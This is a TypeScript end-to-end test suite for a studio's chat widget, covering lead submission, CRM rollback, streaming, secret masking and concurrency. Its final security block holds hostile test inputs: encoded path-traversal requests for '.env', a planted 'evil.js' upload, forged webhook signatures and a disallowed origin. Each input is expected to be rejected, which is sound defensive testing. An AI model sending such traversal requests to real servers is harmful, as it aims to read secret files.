      expect(reloadResponse.status).toBe(200);
      const reloaded = (await reloadResponse.json()) as SessionPayload;
      expect(reloaded.sessionId).toBe(en!.session.sessionId);
      expect(reloaded.activeLead?.id).toBe(en!.done.activeLead?.id);
    },
    30_000,
  );
});

describe('double-reply prevention & CRM rollback', () => {
  it(
    'rejects an invalid phone with one correction and rolls back a lead when every CRM sink fails',
    async () => {
      const app = await rig.boot();
      rig.crm.reset();

      // 1. Invalid phone: validation must fail inside submit_lead and produce ONE correction reply.
      const invalidSession = await openSession(app, 'es');
      const invalidChat = await chat(
        app,
        invalidSession.sessionToken,
        'Quiero reservar un taller en MIA Atelier. Mi teléfono es +7abc1234567.',
      );
      const invalidDone = doneEvent(invalidChat.events);
      expect(invalidDone).toBeDefined();
      expect(invalidDone?.reply).toBe(I18N.es.correction);
      expect(invalidDone?.activeLead).toBeNull();
      expect(
        invalidChat.events.filter((event) => event.type === 'tool').map((event) => event.status),
      ).toEqual(['started', 'failed']);

      const visibleAssistants = app.handle.storage
        .getRecentMessages(invalidSession.sessionId, 20)
        .filter(
          (message) =>
            message.role === 'assistant' &&
            message.content.trim() !== '' &&
            (message.toolCalls?.length ?? 0) === 0,
        );
      expect(visibleAssistants).toHaveLength(1);
      expect(visibleAssistants[0]?.content).toBe(I18N.es.correction);
      expect(countLeads(app)).toBe(0);

      // 2. Every CRM sink down: lead row deleted, admin alert only (never owner), no confirmation.
      rig.crm.reset();
      rig.crm.failCrm = true;
      const failedSession = await openSession(app, 'en');
      const failedChat = await chat(
        app,
        failedSession.sessionToken,
        'I want to book a ceramic workshop at MIA Atelier, my phone is +15551234567.',
      );
      const failedDone = doneEvent(failedChat.events);
      expect(failedDone).toBeDefined();
      expect(failedDone?.reply).toBe(I18N.en.crmError);
      expect(failedDone?.activeLead).toBeNull();
      expect(countLeads(app)).toBe(0);

      const adminMessages = rig.crm.telegramMessages.filter(
        (message) => message.chatId === ADMIN_CHAT && message.status === 200,
      );
      expect(
        adminMessages.some((message) => message.text.includes('crm_lead_dispatch_failed')),
      ).toBe(true);

      // Owner notifications failed too (all sinks down), so the error alert is admin-only.
      const ownerMessages = rig.crm.telegramMessages.filter(
        (message) => message.chatId === OWNER_CHAT,
      );
      expect(ownerMessages.length).toBeGreaterThan(0);
      expect(ownerMessages.every((message) => message.status === 500)).toBe(true);
      expect(ownerMessages.some((message) => message.text.includes('[ERROR]'))).toBe(false);
      expect(ownerMessages.some((message) => message.text.includes('New lead'))).toBe(true);

      // 3. CRM recovers: immediate retry succeeds without a duplicate/cooldown penalty.
      rig.crm.reset();
      rig.crm.failCrm = false;
      const retryChat = await chat(
        app,
        failedSession.sessionToken,
        'Please try the booking again: ceramic workshop at MIA Atelier, +15551234567.',
      );
      const retryDone = doneEvent(retryChat.events);
      expect(retryDone).toBeDefined();
      expect(retryDone?.reply).toBe(I18N.en.confirmed);
      expect(retryDone?.activeLead?.phoneNormalized).toBe('+15551234567');
      expect(retryDone?.reply).not.toContain('wait');
      expect(countLeads(app)).toBe(1);
      expect(
        rig.crm.requests.filter((request) => request.path === '/api/v4/leads/complex'),
      ).toHaveLength(1);
    },
    30_000,
  );
});

describe('mid-stream supersede & merge', () => {
  it(
    'closes the superseded stream and delivers the merged turn exactly once',
    async () => {
      const app = await rig.boot();
      const session = await openSession(app, 'en');

      const firstResponse = await postJson(
        app.baseUrl,
        '/api/widget/chat',
        { message: 'Please slowstream explain the atelier ceramics collection in detail?' },
        { Authorization: `Bearer ${session.sessionToken}` },
      );
      expect(firstResponse.status).toBe(200);
      expect(firstResponse.body).not.toBeNull();

      const reader = firstResponse.body!.getReader();
      const decoder = new TextDecoder();
      let firstText = '';
      let sawToken = false;
      const deadline = Date.now() + 8_000;
      while (!sawToken && Date.now() < deadline) {
        const { value, done } = await reader.read();
        if (done) break;
        firstText += decoder.decode(value, { stream: true });
        if (firstText.includes('"type":"token"')) sawToken = true;
      }
      expect(sawToken).toBe(true);

      // Send the second message while the first answer is still streaming.
      const secondResponsePromise = postJson(
        app.baseUrl,
        '/api/widget/chat',
        { message: 'Also add the atelier workshop schedule?' },
        { Authorization: `Bearer ${session.sessionToken}` },
      );

      for (;;) {
        const { value, done } = await reader.read();
        if (done) break;
        firstText += decoder.decode(value, { stream: true });
      }
      firstText += decoder.decode();

      expect(firstText).toContain('"type":"superseded"');
      expect(firstText).not.toContain('"type":"done"');

      const secondResponse = await secondResponsePromise;
      expect(secondResponse.status).toBe(200);
      const secondText = await secondResponse.text();
      const secondEvents = parseSse(secondText);
      const doneEvents = secondEvents.filter((event) => event.type === 'done') as DoneEvent[];
      expect(doneEvents).toHaveLength(1);
      expect(doneEvents[0]?.reply).toBe(MERGED_ANSWER);
      expect(secondEvents.some((event) => event.type === 'superseded')).toBe(false);
      expect(secondText).not.toContain('"type":"superseded"');
    },
    30_000,
  );
});

describe('studio live reload & restart persistence', () => {
  it(
    'masks secrets, preserves masked placeholders, and persists config/session/lead across a reboot',
    async () => {
      const storagePath = join(rig.dir, 'persist.sqlite');
      const first = await rig.boot({ storagePath });
      rig.crm.reset();

      const put = await fetch(`${first.baseUrl}/api/studio/config`, {
        method: 'PUT',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          llm: {
            provider: 'custom',
            baseUrl: `${rig.llm.baseUrl}/v1`,
            model: 'e2e-live-model',
            apiKey: LLM_KEY,
          },
          persona: { businessName: 'E2E Atelier Live' },
          integrations: {
            amocrm: {
              enabled: true,
              subdomainOrUrl: rig.crm.baseUrl,
              accessToken: AMO_LIVE_TOKEN,
              pipelineId: 3,
              statusId: 4,
            },
            bitrix24: {
              enabled: true,
              webhookUrl: `${rig.crm.baseUrl}/bitrix`,
              assignedById: 5,
              sourceId: 'WEB',
            },
            sheets: {
              enabled: true,
              spreadsheetId: 'sheet-live',
              sheetName: 'Leads',
              webhookUrl: `${rig.crm.baseUrl}/sheets`,
            },
            telegram: {
              enabled: true,
              botToken: TELEGRAM_LIVE_TOKEN,
              ownerChatIds: [OWNER_CHAT],
              adminChatIds: [ADMIN_CHAT],
            },
            webhook: {
              enabled: true,
              url: `${rig.crm.baseUrl}/webhook`,
              secret: WEBHOOK_LIVE_SECRET,
            },
          },
        }),
      });
      expect(put.status).toBe(200);

      const liveConfig = first.handle.getConfig();
      expect(liveConfig.llm.apiKey).toBe(LLM_KEY);
      expect(liveConfig.integrations.amocrm?.accessToken).toBe(AMO_LIVE_TOKEN);
      expect(liveConfig.integrations.telegram?.botToken).toBe(TELEGRAM_LIVE_TOKEN);
      expect(liveConfig.integrations.webhook?.secret).toBe(WEBHOOK_LIVE_SECRET);

      // GET must never leak a raw secret, only { configured, preview }.
      const sanitizedResponse = await getJson(first.baseUrl, '/api/studio/config');
      expect(sanitizedResponse.status).toBe(200);
      const sanitizedText = await sanitizedResponse.text();
      for (const secret of [LLM_KEY, AMO_LIVE_TOKEN, TELEGRAM_LIVE_TOKEN, WEBHOOK_LIVE_SECRET]) {
        expect(sanitizedText).not.toContain(secret);
      }
      const sanitized = JSON.parse(sanitizedText) as {
        llm: { model: string; apiKey: { configured: boolean; preview: string } };
        persona: { businessName: string };
        integrations: {
          amocrm: { accessToken: { configured: boolean; preview: string } };
          bitrix24: { webhookUrl: { configured: boolean; preview: string } };
          sheets: { accessToken: { configured: boolean; preview: string } };
          telegram: { botToken: { configured: boolean; preview: string } };
          webhook: { secret: { configured: boolean; preview: string } };
        };
      };
      expect(sanitized.llm.model).toBe('e2e-live-model');
      expect(sanitized.llm.apiKey).toEqual({ configured: true, preview: '••••9876' });
      expect(sanitized.persona.businessName).toBe('E2E Atelier Live');
      expect(sanitized.integrations.amocrm.accessToken).toEqual({
        configured: true,
        preview: '••••aaaa',
      });
      expect(sanitized.integrations.bitrix24.webhookUrl.configured).toBe(true);
      expect(sanitized.integrations.sheets.accessToken).toEqual({
        configured: false,
        preview: '',
      });
      expect(sanitized.integrations.telegram.botToken).toEqual({
        configured: true,
        preview: '••••cccc',
      });
      expect(sanitized.integrations.webhook.secret).toEqual({
        configured: true,
        preview: '••••dddd',
      });

      // Partial PUT echoing masked SecretStatus must preserve every real secret.
      const partial = await fetch(`${first.baseUrl}/api/studio/config`, {
        method: 'PUT',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          llm: { apiKey: { configured: true, preview: '••••9876' }, temperature: 0.15 },
          integrations: {
            amocrm: { accessToken: { configured: true, preview: '••••aaaa' } },
            telegram: {
              botToken: { configured: true, preview: '••••cccc' },
              ownerChatIds: [OWNER_CHAT, '333'],
            },
            webhook: { secret: { configured: true, preview: '••••dddd' } },
          },
        }),
      });
      expect(partial.status).toBe(200);

      const preserved = first.handle.getConfig();
      expect(preserved.llm.apiKey).toBe(LLM_KEY);
      expect(preserved.llm.temperature).toBe(0.15);
      expect(preserved.integrations.amocrm?.accessToken).toBe(AMO_LIVE_TOKEN);
      expect(preserved.integrations.telegram?.botToken).toBe(TELEGRAM_LIVE_TOKEN);
      expect(preserved.integrations.telegram?.ownerChatIds).toEqual([OWNER_CHAT, '333']);
      expect(preserved.integrations.webhook?.secret).toBe(WEBHOOK_LIVE_SECRET);

      // The live-reloaded LLM client + dispatcher must serve a real turn and persist a lead.
      const session = await openSession(first, 'es');
      const chatMessage = 'Hola, ¿cuánto cuesta el taller de cerámica en MIA Atelier?';
      const chatResult = await chat(first, session.sessionToken, chatMessage);
      const chatDone = doneEvent(chatResult.events);
      expect(chatDone?.reply).toBe(I18N.es.answer);
      expect(chatDone?.activeLead).toBeNull();

      const leadResponse = await postJson(
        first.baseUrl,
        '/api/widget/lead-action',
        {
          action: 'submit_lead',
          lang: 'es',
          name: 'Persistida',
          phone: '+34600111222',
          request_summary: 'Reserva persistente de cerámica',
        },
        { Authorization: `Bearer ${session.sessionToken}` },
      );
      expect(leadResponse.status).toBe(200);
      const leadBody = (await leadResponse.json()) as {
        ok: boolean;
        activeLead: LeadRecord | null;
      };
      expect(leadBody.ok).toBe(true);
      const leadId = leadBody.activeLead?.id;
      expect(leadId).toBeTruthy();
      expect(leadBody.activeLead?.phoneNormalized).toBe('+34600111222');

      // Reboot on the SAME SQLite file with only the original env (persisted config must win).
      await first.close();
      const second = await rig.boot({ storagePath });

      const rebootedConfig = second.handle.getConfig();
      expect(rebootedConfig.llm.apiKey).toBe(LLM_KEY);
      expect(rebootedConfig.llm.model).toBe('e2e-live-model');
      expect(rebootedConfig.integrations.amocrm?.accessToken).toBe(AMO_LIVE_TOKEN);
      expect(rebootedConfig.integrations.telegram?.botToken).toBe(TELEGRAM_LIVE_TOKEN);
      expect(rebootedConfig.integrations.telegram?.ownerChatIds).toEqual([OWNER_CHAT, '333']);
      expect(rebootedConfig.integrations.webhook?.secret).toBe(WEBHOOK_LIVE_SECRET);

      const rebootedHistory = await getJson(second.baseUrl, '/api/widget/history', {
        Authorization: `Bearer ${session.sessionToken}`,
      });
      expect(rebootedHistory.status).toBe(200);
      const history = (await rebootedHistory.json()) as HistoryPayload;
      expect(history.sessionId).toBe(session.sessionId);
      expect(history.messages.map((message) => message.role)).toEqual(['user', 'assistant']);
      expect(history.messages[0]?.content).toBe(chatMessage);
      expect(history.messages[1]?.content).toBe(I18N.es.answer);
      expect(history.activeLead?.id).toBe(leadId);

      const rebootedSessionResponse = await postJson(second.baseUrl, '/api/widget/session', {
        sessionToken: session.sessionToken,
      });
      expect(rebootedSessionResponse.status).toBe(200);
      const rebootedSession = (await rebootedSessionResponse.json()) as SessionPayload;
      expect(rebootedSession.sessionId).toBe(session.sessionId);
      expect(rebootedSession.activeLead?.id).toBe(leadId);
    },
    30_000,
  );
});

describe('concurrency & SQLite WAL stress', () => {
  it(
    'handles 15 concurrent sessions from one IP without SQLITE_BUSY or cross-session leaks',
    async () => {
      const app = await rig.boot({ storagePath: join(rig.dir, 'stress.sqlite') });
      rig.crm.reset();

      const names = [
        'Alma',
        'Boris',
        'Carla',
        'Daria',
        'Elias',
        'Farah',
        'Greta',
        'Hugo',
        'Ines',
        'Jonas',
        'Klara',
        'Leone',
        'Marta',
        'Nadia',
        'Oskar',
      ];
      const question = '¿Cuánto cuesta el taller de cerámica en MIA Atelier?';

      const sessions = await Promise.all(
        names.map(async () => openSession(app, 'es')),
      );
      expect(new Set(sessions.map((session) => session.sessionId)).size).toBe(15);

      const payloads = await Promise.all(
        sessions.map(async (session, index) => {
          const authorization = { Authorization: `Bearer ${session.sessionToken}` };
          const [refresh, chatResult, leadResponse] = await Promise.all([
            postJson(
              app.baseUrl,
              '/api/widget/session',
              { sessionToken: session.sessionToken },
              authorization,
            ),
            postJson(app.baseUrl, '/api/widget/chat', { message: question }, authorization),
            postJson(
              app.baseUrl,
              '/api/widget/lead-action',
              {
                action: 'submit_lead',
                lang: 'es',
                name: names[index],
                phone: `+155500000${String(index + 10)}`,
                request_summary: 'Taller de cerámica concurrente',
              },
              authorization,
            ),
          ]);
          return { refresh, chatResult, leadResponse };
        }),
      );

      for (const [index, payload] of payloads.entries()) {
        expect(payload.refresh.status).toBe(200);

        expect(payload.chatResult.status).toBe(200);
        const chatText = await payload.chatResult.text();
        expect(chatText).not.toContain('SQLITE_BUSY');
        const events = parseSse(chatText);
        expect(events.some((event) => event.type === 'done')).toBe(true);
        expect(events.some((event) => event.type === 'error')).toBe(false);

        expect(payload.leadResponse.status).toBe(200);
        const leadText = await payload.leadResponse.text();
        expect(leadText).not.toContain('SQLITE_BUSY');
        const leadBody = JSON.parse(leadText) as { ok: boolean; activeLead: LeadRecord | null };
        expect(leadBody.ok).toBe(true);
        expect(leadBody.activeLead?.name).toBe(names[index]);
        expect(leadBody.activeLead?.phoneNormalized).toBe(
          `+155500000${String(index + 10)}`,
        );
      }

      const leadIds = new Set<string>();
      for (const [index, session] of sessions.entries()) {
        const activeLead = app.handle.storage.getActiveLead(session.sessionId);
        expect(activeLead).not.toBeNull();
        expect(activeLead?.sessionId).toBe(session.sessionId);
        expect(activeLead?.name).toBe(names[index]);
        expect(activeLead?.phoneNormalized).toBe(`+155500000${String(index + 10)}`);
        leadIds.add(activeLead!.id);
      }
      expect(leadIds.size).toBe(15);
      expect(countLeads(app)).toBe(15);

      const distinct = app.handle.storage
        .getDatabase()
        .prepare('SELECT COUNT(DISTINCT session_id) AS total FROM leads')
        .get() as { total?: number } | undefined;
      expect(Number(distinct?.total ?? 0)).toBe(15);
      expect(app.handle.storage.getPragma('journal_mode')).toBe('wal');
    },
    30_000,
  );
});

describe('adversarial security E2E', () => {
  it(
    'rejects knowledge traversal, unsigned/expired webhooks, and disallowed origins',
    async () => {
      const app = await rig.boot({
        env: {
          MIA_WEBHOOK_SECRET: INBOUND_WEBHOOK_SECRET,
          MIA_ALLOWED_ORIGINS: 'https://allowed.example,https://*.mia.example',
        },
      });

      const traversalCases: Array<{ method: string; path: string; body?: string }> = [
        { method: 'GET', path: '/api/studio/knowledge/..%2F.env' },
        { method: 'GET', path: '/api/studio/knowledge/%2e%2e%2f.env' },
        { method: 'GET', path: '/api/studio/knowledge/..%5Cpackage.json' },
        {
          method: 'PUT',
          path: '/api/studio/knowledge/evil.js',
          body: JSON.stringify({ content: 'console.log("pwned")' }),
        },
      ];
      for (const testCase of traversalCases) {
        const response = await rawRequest(app.baseUrl, testCase.path, {
          method: testCase.method,
          ...(testCase.body !== undefined
            ? {
                headers: { 'Content-Type': 'application/json' },
                body: testCase.body,
              }
            : {}),
        });
        expect([400, 403]).toContain(response.status);
        expect(response.body).not.toContain('pwned');
      }

      const webhookBody = JSON.stringify({
        externalUserId: 'crm-security-e2e',
        text: 'Hello from a signed CRM',
        langHint: 'en',
      });
      const missing = await fetch(`${app.baseUrl}/api/channels/webhook`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: webhookBody,
      });
      expect(missing.status).toBe(401);

      const badSignature = await fetch(`${app.baseUrl}/api/channels/webhook`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-MIA-Timestamp': String(Date.now()),
          'X-MIA-Signature': `sha256=${'0'.repeat(64)}`,
        },
        body: webhookBody,
      });
      expect(badSignature.status).toBe(401);

      const expiredTimestamp = String(Date.now() - 10 * 60_000);
      const expiredSignature = createHmac('sha256', INBOUND_WEBHOOK_SECRET)
        .update(`${expiredTimestamp}.${webhookBody}`, 'utf8')
        .digest('hex');
      const expired = await fetch(`${app.baseUrl}/api/channels/webhook`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-MIA-Timestamp': expiredTimestamp,
          'X-MIA-Signature': `sha256=${expiredSignature}`,
        },
        body: webhookBody,
      });
      expect(expired.status).toBe(401);
      const expiredBody = (await expired.json()) as { reason?: string };
      expect(expiredBody.reason).toBe('expired');

      const validTimestamp = String(Date.now());
      const validSignature = createHmac('sha256', INBOUND_WEBHOOK_SECRET)
        .update(`${validTimestamp}.${webhookBody}`, 'utf8')
        .digest('hex');
      const valid = await fetch(`${app.baseUrl}/api/channels/webhook`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-MIA-Timestamp': validTimestamp,
          'X-MIA-Signature': `sha256=${validSignature}`,
        },
        body: webhookBody,
      });
      expect(valid.status).toBe(200);
      const validBody = (await valid.json()) as { ok: boolean; channel: string };
      expect(validBody.ok).toBe(true);
      expect(validBody.channel).toBe('webhook');

      const evilOrigin = await fetch(`${app.baseUrl}/api/widget/session`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Origin: 'https://evil.example' },
        body: '{}',
      });
      expect(evilOrigin.status).toBe(403);
      expect(evilOrigin.headers.get('access-control-allow-origin')).toBeNull();

      const evilPreflight = await fetch(`${app.baseUrl}/api/widget/session`, {
        method: 'OPTIONS',
        headers: { Origin: 'https://evil.example' },
      });
      expect(evilPreflight.status).toBe(403);
      expect(evilPreflight.headers.get('access-control-allow-origin')).toBeNull();

      const allowedOrigin = await fetch(`${app.baseUrl}/api/widget/session`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Origin: 'https://allowed.example',
        },
        body: '{}',
      });
      expect(allowedOrigin.status).toBe(200);
      expect(allowedOrigin.headers.get('access-control-allow-origin')).toBe(
        'https://allowed.example',
      );

      const wildcardOrigin = await fetch(`${app.baseUrl}/api/widget/session`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Origin: 'https://app.mia.example',
        },
        body: '{}',
      });
      expect(wildcardOrigin.status).toBe(200);
      expect(wildcardOrigin.headers.get('access-control-allow-origin')).toBe(
        'https://app.mia.example',
      );
    },
    30_000,
  );
});
